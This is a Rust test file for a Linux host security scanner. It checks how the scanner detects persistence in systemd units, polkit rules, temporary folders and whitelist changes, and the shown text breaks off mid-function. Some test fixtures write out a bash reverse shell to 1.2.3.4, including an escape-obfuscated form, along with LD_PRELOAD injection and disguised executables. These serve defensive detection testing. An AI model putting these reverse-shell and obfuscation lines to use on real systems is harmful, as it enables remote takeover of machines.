//! Tasks of the review after 0.40.43 (phase 1): each has a test that failed before the change.
//! Made-up files in a temporary directory; nothing on the real system is read or changed.
#![allow(clippy::disallowed_methods)] // tests start programs of their own

use scanner::baseline::Baseline;
use scanner::config::Config;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn sparse(root: &Path, abs: &str, size: u64) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    let file = fs::OpenOptions::new().write(true).create(true).truncate(false).open(&p).expect("open");
    file.set_len(size).expect("set_len");
}

fn scan(root: &Path, modules: &[ModuleId], baseline: Option<&Path>) -> scanner::report::Report {
    let opts = ScanOptions {
        modules: modules.to_vec(),
        baseline_compare: baseline.map(Path::to_path_buf),
        ..ScanOptions::default()
    };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn save_baseline(root: &Path, dir: &Path, modules: &[ModuleId], version: Option<&str>) -> PathBuf {
    let mut first = scan(root, modules, None);
    first.generated_at = "2026-01-01 00:00:00 +0000".into();
    let mut base = Baseline::from_report(&first);
    if let Some(version) = version {
        base.scanner_version = version.into();
    }
    let path = dir.join("baseline.json");
    base.save(&path).expect("save");
    path
}

// ------------------------------------------------------------------ TASK-01

fn new_persistence_level(path: &str, size: Option<u64>) -> Option<Severity> {
    new_persistence_file(path, size, "x\n")
}

fn new_persistence_file(path: &str, size: Option<u64>, content: &str) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    let modules = [ModuleId::Persistence, ModuleId::DesktopSession];
    let base = save_baseline(root, dir.path(), &modules, None);
    match size {
        Some(size) => sparse(root, path, size),
        None => write(root, path, content),
    }
    let report = scan(root, &modules, Some(&base));
    report.findings.iter().find(|f| f.rule == "BASE-PERSIST-NEW" && f.path.as_deref() == Some(path)).map(|f| f.severity)
}

#[test]
fn a_file_named_like_the_evidence_is_not_judged_by_a_shorter_name() {
    // a drop-in that systemd reads, named so that the text before " sha256 " is a tasks.json
    let evil = "/home/anna/.config/systemd/user/x.service.d/tasks.json sha256 x.conf";
    assert_eq!(new_persistence_level(evil, None), Some(Severity::High));
}

#[test]
fn the_real_files_a_user_edits_in_daily_use_stay_medium() {
    let tasks = "{\"version\":\"2.0.0\",\"tasks\":[{\"label\":\"x\",\"type\":\"shell\",\"command\":\"echo hi\",\"runOptions\":{\"runOn\":\"folderOpen\"}}]}";
    let mut judged = 0;
    for (path, content) in [
        ("/home/anna/.config/Code/User/tasks.json", tasks),
        ("/home/anna/.config/mimeapps.list", "[Default Applications]\ntext/plain=kate.desktop\n"),
        ("/home/anna/.local/lib/python3.13/site-packages/x.pth", "/home/anna/lib\n"),
    ] {
        let level = new_persistence_file(path, None, content);
        eprintln!("{path}: {level:?}");
        // (a file that this scan does not record is no case for this: the level is what is judged)
        if let Some(level) = level {
            assert_eq!(level, Severity::Medium, "{path}");
            judged += 1;
        }
    }
    assert!(judged >= 2, "the files are recorded and judged: {judged}");
}

#[test]
fn a_large_new_file_of_a_kind_an_older_baseline_did_not_track_is_low() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\n");
    let base_path = save_baseline(root, dir.path(), &[ModuleId::Persistence], Some("0.1.0"));
    let base = Baseline::load(&base_path).expect("load");
    // /etc/ld.so.conf was not tracked in 0.1.0; here it is larger than the hash limit, so that its
    // text starts with the size and not with a hash
    sparse(root, "/etc/ld.so.conf", 70 * 1024 * 1024);
    let later = scan(root, &[ModuleId::Persistence], None);
    let modules = vec!["persistence".to_string()];
    let (found, _) = scanner::baseline::compare_with(&base, &later.inventory, &modules, &|_, _| false);
    let new = found
        .iter()
        .find(|f| f.rule == "BASE-PERSIST-NEW" && f.path.as_deref() == Some("/etc/ld.so.conf"))
        .expect("a finding");
    assert_eq!(new.severity, Severity::Low, "{new:?}");
    // what the baseline held back is Low as well, however large the file
    let mut held = Baseline::load(&base_path).expect("load");
    held.scanner_version = env!("CARGO_PKG_VERSION").into();
    held.held_back.insert("/etc/ld.so.conf".to_string());
    let (found, _) = scanner::baseline::compare_with(&held, &later.inventory, &modules, &|_, _| false);
    let new = found
        .iter()
        .find(|f| f.rule == "BASE-PERSIST-NEW" && f.path.as_deref() == Some("/etc/ld.so.conf"))
        .expect("a finding");
    assert_eq!(new.severity, Severity::Low, "{new:?}");
}

// ------------------------------------------------------------------ TASK-02

#[test]
fn polkit_rules_are_read_with_comments_and_strings_as_javascript_reads_them() {
    use scanner::modules::persistence::rules::judge_polkit_rule;
    let level = |text: &str| judge_polkit_rule(text).map(|r| r.0);
    let always = "polkit.addRule(function(a, s) { return polkit.Result.YES; });";
    // a "/*" in a comment, or in a string, does not start a comment that eats the rest
    assert_eq!(level(&format!("// see /etc/polkit-1/*\n{always}")), Some(Severity::Critical));
    assert_eq!(
        level("var x = '/*'; polkit.addRule(function(a, s) { return polkit.Result.YES; });"),
        Some(Severity::Critical)
    );
    assert_eq!(
        level("var x = \"//\"; polkit.addRule(function(a, s) { return polkit.Result.YES; });"),
        Some(Severity::Critical)
    );
    // other spellings of yes
    assert_eq!(level("polkit.addRule(function(a, s) { return 'yes'; });"), Some(Severity::Critical));
    assert_eq!(level("polkit.addRule(function(a, s) { return \"yes\"; });"), Some(Severity::Critical));
    assert_eq!(level("polkit.addRule(function(a, s) { return polkit.Result['YES']; });"), Some(Severity::Critical));
    assert_eq!(level("polkit.addRule(function(a, s) { return polkit.Result[\"YES\"]; });"), Some(Severity::Critical));
    // words in a comment at the end of a line limit nothing
    assert_eq!(
        level("polkit.addRule(function(a, s) { return polkit.Result.YES; // action.id subject.user\n});"),
        Some(Severity::Critical)
    );
    assert_eq!(
        level("polkit.addRule(function(a, s) { return polkit.Result.YES; /* action.id */ });"),
        Some(Severity::Critical)
    );
    // a comment that is never closed is something to look at, whatever follows
    assert!(level("/* never closed\npolkit.Result.YES").is_some_and(|s| s >= Severity::Medium));
    // what was there before: commented-out code is no code, and limited rules are as they were
    assert_eq!(level("// return polkit.Result.YES\n/* polkit.spawn( */\n"), None);
    assert_eq!(level("if (subject.user == \"x\") return polkit.Result.YES;"), Some(Severity::High));
    assert_eq!(
        level("if (action.id == \"a.b\" && subject.isInGroup(\"g\")) return polkit.Result.YES;"),
        Some(Severity::Medium)
    );
}

// ------------------------------------------------------------------ TASK-03

fn rules_of(root: &Path) -> Vec<(String, Severity)> {
    scan(root, &[ModuleId::Persistence], None).findings.iter().map(|f| (f.rule.clone(), f.severity)).collect()
}

fn enabled_unit(root: &Path, name: &str, text: &str) {
    write(root, &format!("/etc/systemd/system/{name}"), text);
    fs::create_dir_all(root.join("etc/systemd/system/multi-user.target.wants")).expect("mkdir");
    std::os::unix::fs::symlink(
        format!("../{name}"),
        root.join(format!("etc/systemd/system/multi-user.target.wants/{name}")),
    )
    .expect("link");
}

#[test]
fn systemd_splits_lines_at_a_lone_cr_and_at_nul_and_so_does_the_scanner() {
    for (n, text) in [
        (1, "[Service]\n# note\rExecStart=/tmp/.x/a\n"),
        (2, "[Service]\nSyslogIdentifier=ok\rExecStart=/tmp/.x/a\n"),
        (3, "[Service]\n# note\0ExecStart=/tmp/.x/a\n"),
        (4, "[Service]\nSyslogIdentifier=ok\0ExecStart=/tmp/.x/a\n"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        enabled_unit(root, "x.service", text);
        let found = rules_of(root);
        assert!(found.iter().any(|(r, s)| r == "PERS-SYSTEMD-EXEC" && *s >= Severity::High), "case {n}: {found:?}");
    }
    // a drop-in is read the same way
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    enabled_unit(root, "x.service", "[Service]\nExecStart=/usr/bin/true\n");
    write(root, "/etc/systemd/system/x.service.d/zz.conf", "[Service]\n# note\rExecStartPre=/tmp/.x/a\n");
    let found = rules_of(root);
    assert!(found.iter().any(|(r, s)| r == "PERS-SYSTEMD-DROPIN" && *s >= Severity::High), "{found:?}");
    // an environment file too: a lone CR ends a line there as well
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    enabled_unit(root, "x.service", "[Service]\nExecStart=/usr/bin/true\nEnvironmentFile=/etc/default/x\n");
    write(root, "/etc/default/x", "# x\rLD_PRELOAD=/tmp/a.so\n");
    let found = rules_of(root);
    assert!(found.iter().any(|(r, s)| r == "PERS-SYSTEMD-ENVFILE" && *s >= Severity::High), "{found:?}");
}

#[test]
fn crlf_files_give_what_they_gave() {
    let lf = "[Service]\nExecStart=/tmp/.x/a \\\n  --daemon\nUser=nobody\n";
    let crlf = lf.replace('\n', "\r\n");
    let level = |text: &str| {
        let dir = tempfile::tempdir().expect("tempdir");
        enabled_unit(dir.path(), "x.service", text);
        rules_of(dir.path())
    };
    assert_eq!(level(lf), level(&crlf));
    assert!(level(lf).iter().any(|(r, _)| r == "PERS-SYSTEMD-EXEC"));
    let parsed = scanner::modules::persistence::parse_systemd_unit(&crlf);
    assert!(parsed.iter().any(|(_, k, v)| k == "ExecStart" && v.starts_with("/tmp/.x/a")), "{parsed:?}");
    // desktop and ini files are read as before: a lone CR is no line end there
    let ini = scanner::modules::persistence::parse_unit("[Desktop Entry]\n# note\rExec=/tmp/x\n");
    assert!(ini.is_empty(), "{ini:?}");
}

// ------------------------------------------------------------------ TASK-04

fn exec_level(command: &str) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    enabled_unit(root, "x.service", &format!("[Service]\nExecStart={command}\n"));
    scan(root, &[ModuleId::Persistence], None)
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SYSTEMD-EXEC")
        .map(|f| f.severity)
        .max()
}

fn dropin_level(command: &str) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    enabled_unit(root, "x.service", "[Service]\nExecStart=/usr/bin/true\n");
    write(root, "/etc/systemd/system/x.service.d/zz.conf", &format!("[Service]\nExecStartPre={command}\n"));
    scan(root, &[ModuleId::Persistence], None)
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SYSTEMD-DROPIN")
        .map(|f| f.severity)
        .max()
}

#[test]
fn a_command_is_judged_as_systemd_runs_it() {
    let plain = exec_level("/tmp/evil").expect("a program in /tmp is a finding");
    for spelled in ["/t\\x6dp/evil", "/t\"m\"p/evil", "%T/evil", "/t\\155p/evil", "/t\\u006dp/evil"] {
        assert_eq!(exec_level(spelled), Some(plain), "{spelled}");
        assert!(dropin_level(spelled).is_some_and(|s| s >= Severity::High), "drop-in {spelled}");
    }
    assert_eq!(exec_level("%V/evil"), exec_level("/var/tmp/evil"));
    // a reverse shell with the device name spelled out
    let shell = exec_level("/bin/bash -c \"bash -i >& /dev/t\\x63p/1.2.3.4/4 0>&1\"");
    assert_eq!(shell, Some(Severity::Critical));
}

#[test]
fn what_cannot_be_decoded_is_left_as_it_is_and_the_raw_text_stays_in_the_report() {
    use scanner::modules::persistence::systemd_sees;
    // invalid escapes: no panic, nothing changed
    for text in ["/tmp/\\x", "/tmp/\\xZZ", "/tmp/\\u12", "/tmp/\\", "/tmp/\\9", "%", "%Q/x", "\"unclosed"] {
        let _ = systemd_sees(text);
    }
    assert_eq!(systemd_sees("/tmp/\\xZZ"), "/tmp/\\xZZ");
    assert_eq!(systemd_sees("a\\sb"), "a b");
    assert_eq!(systemd_sees("%%/x"), "%/x");
    // the evidence keeps the text as it stands in the file
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    enabled_unit(root, "x.service", "[Service]\nExecStart=/t\\x6dp/evil\n");
    let report = scan(root, &[ModuleId::Persistence], None);
    let found = report.findings.iter().find(|f| f.rule == "PERS-SYSTEMD-EXEC").expect("finding");
    assert!(found.evidence.contains("/t\\x6dp/evil"), "{}", found.evidence);
}

// ------------------------------------------------------------------ TASK-05

fn script(root: &Path, abs: &str, content: &str) {
    write(root, abs, content);
    fs::set_permissions(root.join(abs.trim_start_matches('/')), fs::Permissions::from_mode(0o755)).expect("chmod");
}

fn tmp_findings(root: &Path) -> Vec<scanner::finding::Finding> {
    scan(root, &[ModuleId::FsPerms], None).findings.into_iter().filter(|f| f.rule == "FS-TMP-EXEC").collect()
}

#[test]
fn many_harmless_folders_do_not_hide_a_hidden_program() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for n in 0..41 {
        script(root, &format!("/tmp/d{n:02}/run.sh"), "#!/bin/sh\necho hi\n");
    }
    script(root, "/var/tmp/.x/a", "\u{7f}ELF hidden program");
    let found = tmp_findings(root);
    let hidden = found.iter().find(|f| f.title.contains("/var/tmp/.x")).expect("a finding of its own");
    assert_eq!(hidden.severity, Severity::High);
    assert!(found.len() <= 42, "{}", found.len());
}

#[test]
fn more_than_forty_serious_folders_leave_one_finding_for_the_rest() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for n in 0..45 {
        script(root, &format!("/dev/shm/d{n:02}/a"), "\u{7f}ELF program");
    }
    let found = tmp_findings(root);
    assert_eq!(found.iter().filter(|f| f.title.starts_with("Program file(s) in a temporary folder")).count(), 40);
    let rest = found.iter().find(|f| f.title.starts_with("More temporary folders")).expect("one for the rest");
    assert_eq!(rest.severity, Severity::High);
    assert_eq!(rest.subjects.len(), 5, "every omitted file is a subject: {:?}", rest.subjects);
    assert!(rest.subjects.iter().all(|s| s.starts_with("/dev/shm/d")));
}

#[test]
fn disguised_files_and_suspicious_scripts_are_counted_apart_in_a_download_folder() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    for n in 0..25 {
        script(root, &format!("/home/anna/Downloads/doc{n:02}.pdf.exe"), "MZ not a document");
        script(
            root,
            &format!("/home/anna/Downloads/tool{n:02}.sh"),
            "#!/bin/bash\nbash -i >& /dev/tcp/1.2.3.4/4 0>&1\n",
        );
    }
    let report = scan(root, &[ModuleId::FsPerms], None);
    let of = |rule: &str| report.findings.iter().filter(|f| f.rule == rule).collect::<Vec<_>>();
    // 20 of each shown on their own, and one finding for the five left of each
    let (disguised, scripts) = (of("FS-DOWNLOAD-DISGUISED"), of("FS-SCRIPT-SUSPICIOUS"));
    assert_eq!(
        disguised.iter().filter(|f| f.title.starts_with("File that pretends")).count(),
        20,
        "{}",
        disguised.len()
    );
    assert_eq!(
        scripts.iter().filter(|f| f.title.starts_with("Script with suspicious")).count(),
        20,
        "{}",
        scripts.len()
    );
    let more_scripts = scripts.iter().find(|f| f.title.starts_with("More ")).expect("one for the rest");
    assert_eq!(more_scripts.severity, Severity::High);
    assert_eq!(more_scripts.subjects.len(), 5);
    assert!(disguised.iter().any(|f| f.title.starts_with("More ") && f.subjects.len() == 5));
}

// ------------------------------------------------------------------ TASK-06

#[test]
fn files_of_a_user_are_hashed_within_a_total_budget() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let own = fs::metadata(root).expect("meta");
    // the files belong to the test user, who is not root: they count against the budget
    assert_ne!(std::os::unix::fs::MetadataExt::uid(&own), 0, "the test is for a user who is not root");
    for n in 0..20 {
        sparse(root, &format!("/usr/local/bin/s{n:02}"), 10 * 1024 * 1024);
        fs::set_permissions(root.join(format!("usr/local/bin/s{n:02}")), fs::Permissions::from_mode(0o4755))
            .expect("chmod");
        sparse(root, &format!("/etc/systemd/system/u{n:02}.service"), 2 * 1024 * 1024);
    }
    let sys = SysRoot::new(root);
    sys.set_hash_budget(60 * 1024 * 1024);
    let opts = ScanOptions { modules: vec![ModuleId::FsPerms, ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&sys, &Config::default(), &opts, &|_| {});
    // no more was read than the budget allows
    assert!(sys.hashed_bytes() <= 60 * 1024 * 1024, "{} bytes", sys.hashed_bytes());
    // the scan finished, and says what it did not do
    assert!(report.notes.iter().any(|n| n.contains("NOT CHECKED") && n.contains("hash")), "{:?}", report.notes);
    let big = report
        .findings
        .iter()
        .find(|f| f.rule == "SCAN-DIR-TOO-BIG" && f.severity == Severity::Medium && f.title.contains("hash"));
    assert!(big.is_some(), "{:?}", report.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
    // every SUID file is still a finding, hashed or not, and still in the inventory
    for n in 0..20 {
        let path = format!("/usr/local/bin/s{n:02}");
        assert!(report.inventory.suid.iter().any(|e| e.path == path), "{path} is in the inventory");
        assert!(
            report.findings.iter().any(|f| f.rule.starts_with("FS-SUID") && f.title.contains(&path)),
            "{path} is a finding"
        );
    }
    // the units are kept too, as what could not be hashed
    assert_eq!(report.inventory.persistence_files.keys().filter(|p| p.ends_with(".service")).count(), 20);
    assert!(report.inventory.persistence_files.values().any(|v| v == "unreadable"));
    // a second scan with the same root starts with the whole budget
    let again = run_scan(&sys, &Config::default(), &opts, &|_| {});
    assert!(again.notes.iter().any(|n| n.contains("NOT CHECKED") && n.contains("hash")));
    assert!(sys.hashed_bytes() <= 60 * 1024 * 1024, "{} bytes in the second scan", sys.hashed_bytes());
}

// ------------------------------------------------------------------ TASK-07

#[test]
fn why_a_program_was_deleted_is_worked_out_once_however_many_sockets_it_holds() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // a day ago by this machine's clock: a fixed date goes stale (the process has run for 3.5 days)
    let a_day_ago =
        scanner::clock::local(scanner::clock::now() - std::time::Duration::from_secs(86_400), "%Y-%m-%d %H:%M:%S");
    write(root, "/var/log/dpkg.log", &format!("{a_day_ago} remove x:amd64 1.0 <none>\n"));
    write(root, "/proc/uptime", "300000.00 1000.00\n");
    write(root, "/proc/300/stat", "300 (x) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    write(root, "/proc/300/status", "Name:\tx\nPPid:\t1\nUid:\t1000 1000 1000 1000\n");
    write(root, "/proc/300/cmdline", "x");
    symlink("/usr/bin/x (deleted)", root.join("proc/300/exe")).expect("exe");
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    let mut table = String::from(hdr);
    for n in 0..300u32 {
        let (port, inode) = (20000 + n, 7000 + n);
        table.push_str(&format!("   {n}: 00000000:{port:04X} 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 {inode} 1 0 100 0 0 10 0\n"));
        let fd = root.join(format!("proc/300/fd/{}", 10 + n));
        fs::create_dir_all(fd.parent().expect("fd folder")).expect("mkdir");
        symlink(format!("socket:[{inode}]"), fd).expect("socket");
    }
    write(root, "/proc/net/tcp", &table);
    let sys = SysRoot::new(root);
    let opts = ScanOptions { modules: vec![ModuleId::NetProc], ..ScanOptions::default() };
    let report = run_scan(&sys, &Config::default(), &opts, &|_| {});
    assert_eq!(sys.removal_log_reads(), 1, "the log is read once for the scan");
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "NET-DELETED-SOCKET").collect();
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].subjects.len(), 300, "every socket is a subject");
    // the removal explains the deletion, as before: Medium
    assert_eq!(found[0].severity, Severity::Medium);
}

// ------------------------------------------------------------------ TASK-08

mod watch_during_a_run {
    use super::*;
    use scanner::helper::{handle, watched_for, Mode, Places, Request};
    use scanner::watch::{acknowledge, check, consume_helper_notes, record, stays_shut, while_running, Watched};

    fn places(dir: &Path) -> Places {
        Places {
            root: SysRoot::new(dir.join("root")),
            whitelist: dir.join("etc/scanner/whitelist.toml"),
            baselines: dir.join("var/lib/scanner"),
            reports: dir.join("var/log/scanner"),
            last_scan: dir.join("var/lib/scanner/last-scan.json"),
            lock_dir: dir.join("run/scanner"),
            journal: false,
        }
    }

    fn after_a_first_night(dir: &Path) -> (Places, Watched) {
        let places = places(dir);
        fs::create_dir_all(places.whitelist.parent().expect("folder")).expect("mkdir");
        fs::write(&places.whitelist, Config::default().to_toml().expect("toml")).expect("write");
        fs::create_dir_all(&places.baselines).expect("mkdir");
        let w = watched_for(&places);
        let (_, snapshot) = check(&w);
        record(&w, &snapshot, None).expect("record");
        (places, w)
    }

    fn hide(places: &Places) {
        let request = Request::HideRule { rule: "INT-CLOCK".into(), confirm_rule_id: None };
        assert!(handle(&request, Mode::Change, Some(1001), places).ok);
    }

    fn rules(found: &[scanner::finding::Finding]) -> Vec<&str> {
        found.iter().map(|f| f.rule.as_str()).collect()
    }

    #[test]
    fn a_change_through_the_window_during_the_run_is_no_alarm_and_is_told_the_next_night() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let (found, snapshot) = check(&w);
        assert!(found.is_empty());
        // the scan runs; the window changes the whitelist meanwhile
        hide(&places);
        let during = while_running(&w, &snapshot, None);
        assert!(during.is_empty(), "{:?}", rules(&during));
        record(&w, &snapshot, None).expect("record");
        // the next night: nothing to alarm, one thing to tell
        let (next, snapshot) = check(&w);
        assert_eq!(rules(&next), ["CFG-WHITELIST-WINDOW"]);
        consume_helper_notes(&w, &snapshot.helper_notes).expect("consumed");
        let (after, _) = check(&w);
        assert!(after.is_empty(), "{:?}", rules(&after));
    }

    fn keep_report(places: &Places, findings: Vec<scanner::finding::Finding>) {
        let report = scanner::report::Report {
            generated_at: scanner::clock::local(scanner::clock::now(), scanner::clock::STAMP),
            findings,
            ..scanner::report::Report::default()
        };
        fs::create_dir_all(places.last_scan.parent().expect("folder")).expect("mkdir");
        fs::write(&places.last_scan, serde_json::to_vec(&report).expect("json")).expect("write");
    }

    #[test]
    fn hiding_a_rule_that_can_find_something_serious_is_told_as_high_the_next_night() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let request = Request::HideRule { rule: "NET-REVSHELL".into(), confirm_rule_id: Some("NET-REVSHELL".into()) };
        assert!(handle(&request, Mode::Change, Some(1001), &places).ok);
        let (next, snapshot) = check(&w);
        let told: Vec<_> = next.iter().filter(|f| f.rule == "CFG-WHITELIST-WINDOW-SERIOUS").collect();
        assert_eq!(told.len(), 1, "{:?}", rules(&next));
        assert_eq!(told[0].severity, Severity::High);
        assert!(told[0].evidence.contains("NET-REVSHELL"), "{}", told[0].evidence);
        // nothing else is raised, and the watch is not held shut by it
        assert!(!rules(&next).contains(&"CFG-WHITELIST-CHANGED"));
        assert!(!stays_shut(&next));
        // it cannot be hidden by the whitelist it tells about, and it is told once
        assert!(!scanner::rules::can_be_hidden("CFG-WHITELIST-WINDOW-SERIOUS"));
        consume_helper_notes(&w, &snapshot.helper_notes).expect("consumed");
        assert!(check(&w).0.is_empty());
        // the rule stays named in every report afterwards
        let cfg = Config::load(&places.whitelist).expect("load");
        assert!(scanner::report::Hidden::of(&cfg, 0).serious_rules.contains(&"NET-REVSHELL".to_string()));
    }

    #[test]
    fn approving_a_high_finding_is_told_as_high_and_named_in_every_report() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let finding =
            scanner::finding::Finding::new(Severity::Critical, "test", "PERS-CRON-CMD", "Suspicious cron job")
                .about(["/etc/cron.d/evil".to_string()]);
        keep_report(&places, vec![finding]);
        let request = Request::ApproveFinding {
            rule: "PERS-CRON-CMD".into(),
            title: "Suspicious cron job".into(),
            severity: Severity::Critical,
            subjects: vec!["/etc/cron.d/evil".into()],
        };
        let reply = handle(&request, Mode::Change, Some(1001), &places);
        assert!(reply.ok, "{:?}", reply.error);
        let (next, _) = check(&w);
        assert!(rules(&next).contains(&"CFG-WHITELIST-WINDOW-SERIOUS"), "{:?}", rules(&next));
        assert!(!rules(&next).contains(&"CFG-WHITELIST-WINDOW"), "not also as Info");
        // a report names it, every night, also after it was told
        let cfg = Config::load(&places.whitelist).expect("load");
        let hidden = scanner::report::Hidden::of(&cfg, 0);
        assert_eq!(hidden.serious_approvals, ["PERS-CRON-CMD · Suspicious cron job"]);
        assert!(
            hidden.named().iter().any(|l| l.contains("Approved though they were High or Critical")),
            "{:?}",
            hidden.named()
        );
    }

    #[test]
    fn a_change_that_only_hides_low_things_stays_info() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let finding = scanner::finding::Finding::new(Severity::Low, "test", "PERS-HISTORY", "History is off")
            .about(["/home/a/.bashrc".to_string()]);
        keep_report(&places, vec![finding]);
        let request = Request::ApproveFinding {
            rule: "PERS-HISTORY".into(),
            title: "History is off".into(),
            severity: Severity::Low,
            subjects: vec!["/home/a/.bashrc".into()],
        };
        assert!(handle(&request, Mode::Change, Some(1001), &places).ok);
        hide(&places);
        let (next, _) = check(&w);
        assert_eq!(rules(&next), ["CFG-WHITELIST-WINDOW"]);
        assert_eq!(next[0].severity, Severity::Info);
    }

    #[test]
    fn a_package_upgrade_during_the_run_is_no_alarm_and_needs_no_telling() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (_, w) = after_a_first_night(dir.path());
        fs::write(&w.whitelist, "allowed_listen_ports = [\"tcp/22\"]\n").expect("write");
        let (_, snapshot) = {
            // the whitelist before the run is the one the night before saw
            fs::write(&w.whitelist_copy, "allowed_listen_ports = [\"tcp/22\"]\n").expect("copy");
            check(&w)
        };
        // the package's --update-config adds default entries during the run
        let old = fs::read_to_string(&w.whitelist).expect("read");
        scanner::config_update::update_file(&w.whitelist).expect("update");
        let new = fs::read_to_string(&w.whitelist).expect("read");
        assert!(scanner::watch::follow_update(&w, &old, &new).expect("follow"));
        let during = while_running(&w, &snapshot, None);
        assert!(during.is_empty(), "{:?}", rules(&during));
        record(&w, &snapshot, None).expect("record");
        let (next, _) = check(&w);
        assert!(next.is_empty(), "{:?}", rules(&next));
    }

    #[test]
    fn a_change_between_while_running_and_record_is_not_written_over() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let (_, snapshot) = check(&w);
        assert!(while_running(&w, &snapshot, None).is_empty());
        // the window changes the whitelist after the run looked, before it records
        hide(&places);
        record(&w, &snapshot, None).expect("record");
        let (next, _) = check(&w);
        assert!(!rules(&next).contains(&"CFG-WHITELIST-CHANGED"), "the old copy was written back: {:?}", rules(&next));
        assert!(rules(&next).contains(&"CFG-WHITELIST-WINDOW"));
    }

    #[test]
    fn a_hand_change_during_the_run_is_still_high_that_night_and_the_next() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = after_a_first_night(dir.path());
        let (_, snapshot) = check(&w);
        let text = fs::read_to_string(&w.whitelist).expect("read");
        fs::write(&w.whitelist, text.replace("ignore_rules = []", "ignore_rules = [\"NET-REVSHELL\"]"))
            .expect("by hand");
        let during = while_running(&w, &snapshot, None);
        assert!(rules(&during).contains(&"CFG-WHITELIST-CHANGED"));
        assert!(stays_shut(&during));
        // then a change through the window as well: the hand change is still reported
        hide(&places);
        let (next, _) = check(&w);
        assert!(rules(&next).contains(&"CFG-WHITELIST-CHANGED"), "{:?}", rules(&next));
        // and acknowledging overwrites the copy
        acknowledge(&w).expect("acknowledged");
        assert!(check(&w).0.is_empty() || !rules(&check(&w).0).contains(&"CFG-WHITELIST-CHANGED"));
    }

    #[test]
    fn the_notes_that_were_read_are_the_ones_that_are_removed() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (_, w) = after_a_first_night(dir.path());
        let notes = w.whitelist_copy.with_file_name("whitelist-helper-changes");
        fs::write(&notes, "first\nsecond\n").expect("write");
        let (_, snapshot) = check(&w);
        assert_eq!(snapshot.helper_notes, ["first", "second"]);
        // while the run was going the list was cut at its end and grew: the first is gone, one is new
        fs::write(&notes, "second\nthird\n").expect("write");
        consume_helper_notes(&w, &snapshot.helper_notes).expect("consumed");
        assert_eq!(fs::read_to_string(&notes).expect("read"), "third\n", "only what was read goes");
    }

    #[test]
    fn the_service_gets_a_folder_for_the_lock_that_stays() {
        let service = fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("packaging/scanner-diff.service"))
            .expect("read");
        for line in ["RuntimeDirectory=scanner", "RuntimeDirectoryMode=0700", "RuntimeDirectoryPreserve=yes"] {
            assert!(service.lines().any(|l| l.trim() == line), "{line} is missing");
        }
    }
}

// ------------------------------------------------------------------ TASK-09

mod structured_fields {
    use super::*;

    fn elf(fill: u8) -> Vec<u8> {
        let mut bytes = b"\x7fELF".to_vec();
        bytes.resize(4_000, fill);
        bytes
    }

    fn put(root: &Path, abs: &str, content: &[u8], mode: u32) {
        let p = root.join(abs.trim_start_matches('/'));
        fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
        fs::write(&p, content).expect("write");
        fs::set_permissions(&p, fs::Permissions::from_mode(mode)).expect("chmod");
    }

    fn process(root: &Path, pid: u32, exe: &str) {
        let name = exe.rsplit('/').next().unwrap_or("p");
        write(
            root,
            &format!("/proc/{pid}/stat"),
            &format!("{pid} ({name}) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
        );
